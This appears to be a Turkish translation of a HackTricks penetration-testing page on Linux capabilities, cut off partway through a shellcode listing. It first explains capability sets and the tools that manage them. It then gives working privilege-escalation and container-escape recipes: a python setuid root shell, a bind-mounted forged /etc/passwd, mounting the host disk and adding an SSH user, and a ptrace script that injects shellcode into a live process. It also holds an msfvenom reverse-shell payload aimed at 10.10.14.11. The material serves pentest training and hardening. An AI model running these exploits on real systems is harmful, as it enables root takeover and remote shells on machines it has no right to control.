# <span class="translation-source-anchor" id="linux-capabilities"></span>Linux Yetenekleri

{{#include ../../banners/hacktricks-training.md}}

Linux yetenekleri **root ayrıcalıklarını daha küçük, birbirinden ayrı birimlere böler** ve süreçlerin bu ayrıcalıkların bir alt kümesine sahip olmasını sağlar. Gereksiz yere tam root ayrıcalıkları vermeyerek riskleri en aza indirir.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>Sorun:

- Normal kullanıcıların ham soketleri açma veya 1024'ün altındaki İnternet bağlantı noktalarına bağlanma gibi işlemler için izinleri sınırlıdır; yetenekler, tam root ayrıcalığı yerine yalnızca gereken işlemi gerçekleştirme izni verebilir.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>Yetenek Kümeleri:

Linux bu yetenek kümelerini her iş parçacığı için sunar ve çekirdek, süreç kimlik bilgilerini değiştirdiğinde veya bir dosyayı çalıştırdığında bunlara ilişkin kısıtlamaları uygular.<sup>[[14]](#references)</sup>

1. **Miras alınan (CapInh)**:

   - **Amaç**: Çalıştırılan dosyada eşleşen, miras alınabilir dosya yetenekleri bulunduğunda `execve()` sonrasında izin verilen kümeye katkıda bulunabilecek yetenekleri belirtir.
   - **İşlevsellik**: İş parçacığının miras alınabilir kümesi `execve()` boyunca korunur; ancak bu, söz konusu yetenekleri tek başına etkinleştirmez.
   - **Kısıtlamalar**: Bu kümeye yetenek eklemek, izin verilen ve sınırlandırıcı kümeler tarafından kısıtlanır.<sup>[[14]](#references)</sup>

2. **Etkin (CapEff)**:

   - **Amaç**: Bir sürecin herhangi bir anda gerçekten kullandığı yetenekleri temsil eder.
   - **İşlevsellik**: Çekirdeğin çeşitli işlemlere izin vermek için denetlediği yetenekler kümesidir. Dosyalarda bu küme, dosyanın izin verilen yeteneklerinin etkin kabul edilip edilmeyeceğini belirten bir bayrak olabilir.
   - **Önemi**: Etkin küme, anlık ayrıcalık denetimleri açısından kritik önem taşır ve sürecin kullanabileceği etkin yetenekler kümesi olarak işlev görür.

3. **İzin verilen (CapPrm)**:

   - **Amaç**: Bir sürecin sahip olabileceği en fazla yetenek kümesini tanımlar.
   - **İşlevsellik**: Bir süreç, izin verilen kümedeki bir yeteneği etkin kümesine yükselterek kullanabilir. Ayrıca izin verilen kümesinden yetenekleri çıkarabilir.
   - **Sınır**: Bir yetenek bu kümeden çıkarılırsa, onu sağlayan bir dosya çalıştırılmadıkça veya başka bir ayrıcalıklı geçiş gerçekleşmedikçe normalde geri yüklenemez.<sup>[[14]](#references)</sup>

4. **Sınırlandırıcı (CapBnd)**:

   - **Amaç**: Bir sürecin `execve()` sırasında bir dosyadan edinebileceği yetenekleri ve miras alınabilir kümesine ekleyebileceği yetenekleri sınırlar.
   - **İşlevsellik**: Bu küme `fork()` sırasında miras alınır ve `execve()` boyunca korunur; çağıran süreçte `CAP_SETPCAP` varsa bu kümeden yetenekler çıkarılabilir.
   - **Kullanım durumu**: Gereksiz yetenekleri bu kümeden çıkarmak, daha sonra ayrıcalık edinilmesini sınırlar.<sup>[[14]](#references)</sup>

5. **Ortam (CapAmb)**:
   - **Amaç**: Seçilen yeteneklerin ayrıcalıksız bir programın `execve()` işlemi boyunca izin verilen ve etkin kalmasını sağlar.
   - **İşlevsellik**: Yürütülen dosya ayrıcalıklı olmadığında, izin verilen ve etkin yeni kümelere ortam yetenekleri eklenir.
   - **Kısıtlamalar**: Bir yetenek yalnızca hem izin verilenler hem de devralınabilirler kümelerinde bulunduğu sürece ortam yeteneği olabilir; set-user-ID/set-group-ID dosyası ya da yeteneklere sahip bir dosya yürütüldüğünde ortam kümesi temizlenir.<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>Süreçler ve İkili Dosya Yetenekleri

### <span class="translation-source-anchor" id="processes-capabilities"></span>Süreç Yetenekleri

Belirli bir sürecin yeteneklerini görmek için /proc dizinindeki **status** dosyasını kullanın. Daha fazla ayrıntı içerdiğinden, yalnızca Linux yetenekleriyle ilgili bilgilerle sınırlayalım.\
Çalışan tüm süreçlerin yetenek bilgilerinin iş parçacığı başına tutulduğunu, dosya yeteneklerinin ise `security.capability` genişletilmiş özniteliklerinde saklandığını unutmayın.<sup>[[14]](#references)[[15]](#references)</sup>

Yetenek tanımlarını /usr/include/linux/capability.h dosyasında bulabilirsiniz.

Mevcut sürecin yeteneklerini `cat /proc/self/status` komutuyla veya `capsh --print` ile, diğer süreçlerinkileri ise `/proc/<pid>/status`.<sup>[[15]](#references)[[26]](#references)</sup> ile bulabilirsiniz.

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

Bu komut çoğu sistemde beş yetenek satırı döndürmelidir.<sup>[[15]](#references)</sup>

- CapInh = Devralınan yetenekler
- CapPrm = İzin verilen yetenekler
- CapEff = Etkin yetenekler
- CapBnd = Sınırlandırma kümesi
- CapAmb = Ortam yetenekleri kümesi

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

Bu onaltılık sayılar bir anlam ifade etmiyor. `capsh` yardımcı programını kullanarak bunları yetenek adlarına dönüştürebiliriz.<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

Şimdi `ping` tarafından kullanılan **yetenekleri** kontrol edelim:

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Bu yöntem işe yarasa da daha kolay bir yol daha var. Çalışan bir sürecin yeteneklerini görmek için **getpcaps** aracını süreç kimliğinin (PID) ardından kullanın; araç bir PID listesini de kabul eder.<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

Ağı dinleyebilmesi için ikili dosyaya `cap_net_admin` ve `cap_net_raw` verdikten sonra `tcpdump` yeteneklerini kontrol edelim (`tcpdump`, 9562 numaralı süreçte çalışıyor).<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Gördüğünüz gibi, yetenekler bir süreci incelemenin iki yönteminden elde edilen sonuçlarla örtüşüyor. `getpcaps` aracı, hedef sürecin yeteneklerini sorgulamak ve metin biçiminde yazdırmak için libcap'i kullanır; bir veya daha fazla PID kabul eder.<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>İkili Dosya Yetenekleri

İkili dosyalar, yürütme sırasında uygulanan dosya yeteneklerine sahip olabilir. Örneğin bir `ping` ikili dosyası `cap_net_raw` yeteneğini taşıyabilir.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

`getcap -r` kullanarak **yeteneklere sahip ikili dosyaları arayabilirsiniz** .<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>capsh ile yetenekleri kaldırma

Etkin bounding kümesinden `CAP_NET_RAW` öğesini kaldırırsak, bu yeteneğe ihtiyaç duyan bir program artık onu kullanamamalıdır.<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

_capsh_ çıktısının yanı sıra, _tcpdump_ komutunun kendisi de bir hata vermelidir.

> /bin/bash: /usr/sbin/tcpdump: İşleme izin verilmiyor

Bu hata, `CAP_NET_RAW` bounding kümesinden kaldırıldıktan sonra `tcpdump`'ın istenen dosya yeteneğiyle çalıştırılamadığını gösterir.

### <span class="translation-source-anchor" id="remove-capabilities"></span>Yetenekleri Kaldırma

Bir dosyanın yeteneklerini `setcap -r` ile kaldırabilirsiniz.<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>Kullanıcı Yetenekleri

Linux, dosya yeteneklerini doğrudan oturum açan bir kullanıcıya atamaz, ancak `pam_cap` PAM modülü, kimliği doğrulanmış oturumlar için devralınabilir yetenekleri `/etc/security/capability.conf` dosyasını kullanarak ayarlayabilir.<sup>[[16]](#references)</sup> Her girdi, virgülle ayrılmış yetenek adlarını veya numaralarını şu kişilere eşler: bir veya daha fazla kullanıcı adı.<sup>[[17]](#references)</sup>
Dosya örneği:

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>Ortam Yetenekleri

Aşağıdaki programı derleyerek **yetenek sağlayan bir ortamda bir bash kabuğu başlatmak** mümkün olur.<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

**Derlenmiş ambient ikilisi tarafından çalıştırılan bash** içinde **yeni yetenekleri** gözlemlemek mümkündür (normal bir kullanıcının "current" bölümünde hiçbir yeteneği bulunmaz).<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> **Yalnızca hem izin verilenler hem de devralınabilirler kümelerinde bulunan** yetenekleri ekleyebilirsiniz.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>Yetenek Farkındalığı Olan / Yetenekleri Göz Ardı Eden İkililer

Yetenekleri göz ardı eden ikili, dosya yeteneklerine sahip olup bunları yönetmek için libcap kullanmayan bir programdır. Dosyanın effective biti ayarlanmışsa çekirdek, dosyanın izin verilen yeteneklerini sürecin etkin kümesinde etkinleştirir; süreç izin verilen yeteneklerin tümünü alamazsa çalıştırma başarısız olabilir.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>Hizmet Yetenekleri

Root olarak çalışan bir sistem hizmeti, çalıştırma ortamı yeteneklerini kısıtlamadığı sürece geniş kapsamlı yeteneklerini koruyabilir. Bir systemd biriminde `User=` hizmet kullanıcısını seçer, `AmbientCapabilities=` ise çalıştırılan sürecin ambient kümesine adlandırılmış yetenekleri ekler.<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Docker Kapsayıcılarındaki Yetenekler

Docker, kapsayıcıları `--cap-add` ve `--cap-drop` ile değiştirilebilen varsayılan bir yetenek kümesiyle başlatır; örnek bir kapsayıcı `amicontained` ile incelenebilir.<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>Yetki Yükseltme / Kapsayıcıdan Kaçış

Yetenekler, ayrıcalıklı işlemleri gerçekleştirdikten sonra **kendi süreçlerinizi kısıtlamak istediğinizde** yararlıdır (ör. chroot kurduktan ve bir sokete bağlandıktan sonra). Ancak bunlara, daha sonra root olarak çalıştırılan kötü amaçlı komutlar veya bağımsız değişkenler aktararak istismar edilebilirler.<sup>[[2]](#references)</sup>

Programlara `setcap` ile dosya yetenekleri atayabilir, bunları `getcap` ile sorgulayabilirsiniz.<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

Dosya yetenekleri metninde `+ep`, adı belirtilen yeteneği etkin ve izin verilen kümelere ekler; `-` seçili bayrakları kaldırır.<sup>[[21]](#references)</sup>

Yeteneklere sahip programları sistemde veya bir klasörde bulmak için `getcap -r` kullanın.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>İstismar örneği

Aşağıdaki örnekte `/usr/bin/python2.6` ikilisinin ayrıcalık yükseltmesine açık olduğu görülüyor:

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

`tcpdump` uygulamasının **herhangi bir kullanıcının paketleri izlemesine izin vermek** için ihtiyaç duyduğu **yetenekler** :

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>Yetenek adının belirtilmediği özel durum

libcap'in metin biçiminde, `getcap myelf` komutunun `myelf =ep` bildirmesi, **tüm yeteneklerin** etkin ve izin verilen olarak işaretlendiği anlamına gelir; ancak bu, işlemi yürüten sürecin sınırlandırma kümesine, kullanıcı ad alanına ve diğer yürütme kısıtlamalarına tabidir. Boş dosya yetenek kümesi `myelf =` şeklindedir (`e` veya `p` olmadan); yetenek özniteliği olmayan bir dosyadan farklıdır. `=ep` dosyası tek başına sürecin UID'sini root olarak değiştirmez; ancak `CAP_DAC_READ_SEARCH` veya `CAP_DAC_OVERRIDE` kullanabilen bir program, Unix UID'si nedeniyle normalde okuyamayacağı dosyaları okuyabilir. Girdi seçeneklerini ayrıcalıklı bir dosya okuma yolu olarak değerlendirmeden önce gerçek yürütülebilir dosyanın kipini, ad alanını ve etkin yeteneklerini doğrulayın. libcap'in [yetenek metin biçimine](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html) ve [boş değer davranışına](https://man7.org/linux/man-pages/man8/getcap.8.html) bakın.<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** , aygıtları bağlama veya çekirdek özelliklerini değiştirme gibi kapsamlı **yönetim ayrıcalıkları** nedeniyle çoğu zaman root'a yakın bir yetki düzeyiyle eş tutulan, son derece güçlü bir Linux yeteneğidir. Tüm sistemleri taklit eden kapsayıcılar için vazgeçilmez olsa da **`CAP_SYS_ADMIN` ciddi güvenlik sorunları doğurur**; ayrıcalık yükseltme ve sistemin ele geçirilmesi potansiyeli nedeniyle bu durum özellikle kapsayıcılaştırılmış ortamlarda geçerlidir. Bu nedenle, kullanımına sıkı güvenlik değerlendirmeleri ve dikkatli yönetim eşlik etmelidir; saldırı yüzeyini en aza indirmek ve **en az ayrıcalık ilkesine** uymak için uygulamaya özel kapsayıcılarda bu yeteneğin kaldırılması güçlü biçimde tercih edilmelidir.<sup>[[14]](#references)</sup>

Ad alanı geçişlerinde kapsam önemlidir: `setns()`, `CAP_SYS_ADMIN` yeteneğini hedefin sahibi olan kullanıcı ad alanına göre denetler. Bir bağlama ad alanına girmek, çağıranın kullanıcı ad alanında `CAP_SYS_CHROOT` yeteneğini de gerektirir. Bu nedenle yalnızca özel olarak yeniden eşlenmiş bir kullanıcı ad alanında bulunan bir yetenek, ilk ana makine ad alanlarına keyfî biçimde girmeye izin vermez.<sup>[[14]](#references)</sup>

**İkili dosyayla örnek**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

Python kullanarak değiştirilmiş bir _passwd_ dosyasını gerçek _passwd_ dosyasının üzerine bağlayabilirsiniz:

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

Son olarak değiştirilmiş `passwd` dosyasını `/etc/passwd` üzerine **bağlayın** :

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

Böylece "password" parolasını kullanarak **root olarak `su` yapabilirsiniz** .

**Ortamla örnek (Docker kapsayıcısından kaçış)**

Docker kapsayıcısında etkin olan yetenekleri şu komutla kontrol edebilirsiniz:

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Önceki çıktıda SYS_ADMIN yeteneğinin etkin olduğunu görebilirsiniz.<sup>[[14]](#references)</sup>

- **Bağlama**

Uygun aygıt ve ad alanı erişimiyle bu, bir Docker kapsayıcısının **bir ana makine diskini bağlamasına ve içeriğine erişmesine** olanak tanıyabilir. Aygıt düğümü gerçek bir ana makine aygıtını temsil etmeli, aygıt cgroup'u buna izin vermeli ve blok tabanlı bir dosya sistemini bağlamak için ilk kullanıcı ad alanında `CAP_SYS_ADMIN` gerekir.<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **Tam erişim**

Önceki yöntemde bir ana makine diskine erişmeyi başardık.\
Ana makine bir **ssh** sunucusu çalıştırıyorsa, **bağlanan diskin içinde bir kullanıcı oluşturabilir** ve SSH üzerinden erişebilirsiniz.<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

`/mnt/host` altında doğrudan okuma ve yazma işlemleri zaten ana makinenin dosya sistemine erişim anlamına gelir. Son `chroot` yalnızca yol adlarını kullanmayı kolaylaştırır ve ayrıca `CAP_SYS_CHROOT` gerektirir; kaçışı sağlayan adım bu değildir.

## CAP_SYS_PTRACE

`CAP_SYS_PTRACE` ile bir süreç, PID ad alanında görünür olan diğer süreçleri izleyebilir ve inceleyebilir. Bir Docker kapsayıcısından ana makine süreçlerini hedeflemek için `--pid=host` ile ana makinenin PID ad alanını paylaşın (ya da hedefi içeren bir ad alanına katılın).<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** , `ptrace(2)` tarafından sağlanan hata ayıklama ve sistem çağrısı izleme işlevlerini ve `process_vm_readv(2)` ile `process_vm_writev(2)` gibi süreçler arası bellek erişim çağrılarını kullanma olanağı verir. Tanılama ve izleme amacıyla güçlü olsa da `CAP_SYS_PTRACE`, `ptrace(2)` üzerinde seccomp filtresi gibi kısıtlayıcı önlemler olmadan etkinleştirilirse sistem güvenliğini ciddi ölçüde zayıflatabilir. Özellikle, [buradaki gibi kavram kanıtı (PoC) örneklerinde](https://gist.github.com/thejh/8346f47e359adecd1d53) gösterildiği üzere, seccomp tarafından getirilenler başta olmak üzere diğer güvenlik kısıtlamalarını aşmak için kullanılabilir.<sup>[[10]](#references)</sup>

**İkili dosya örneği (python)**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**İkili dosya örneği (gdb)**

`gdb` yeteneğine sahip `ptrace`:

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

Bir hata ayıklayıcıdaki yetenek, yalnızca inceleme için bir ipucudur. Geçerli sürecin o dosyayı (grup ve ACL izinleri dâhil) çalıştırıp çalıştıramadığını, çalıştırma sonrasında `CAP_SYS_PTRACE` yeteneğinin etkin olup olmadığını, ve daha yüksek ayrıcalıklı bir hedefin aynı PID ad alanında görünür ve bağlanılabilir olup olmadığını kontrol edin. `no_new_privs`, bir `nosuid` bağlaması, yetenek sınır kümesi, Yama, seccomp veya bir LSM sonucu değiştirebilir. [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) ve [çekirdeğin Yama belgelerine](https://docs.kernel.org/admin-guide/LSM/Yama.html) bakın. Bir hedefe bağlanmadan dosya ve süreç meta verilerini listeleyin.

gdb aracılığıyla belleğe enjekte etmek için msfvenom ile bir shellcode oluşturun

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
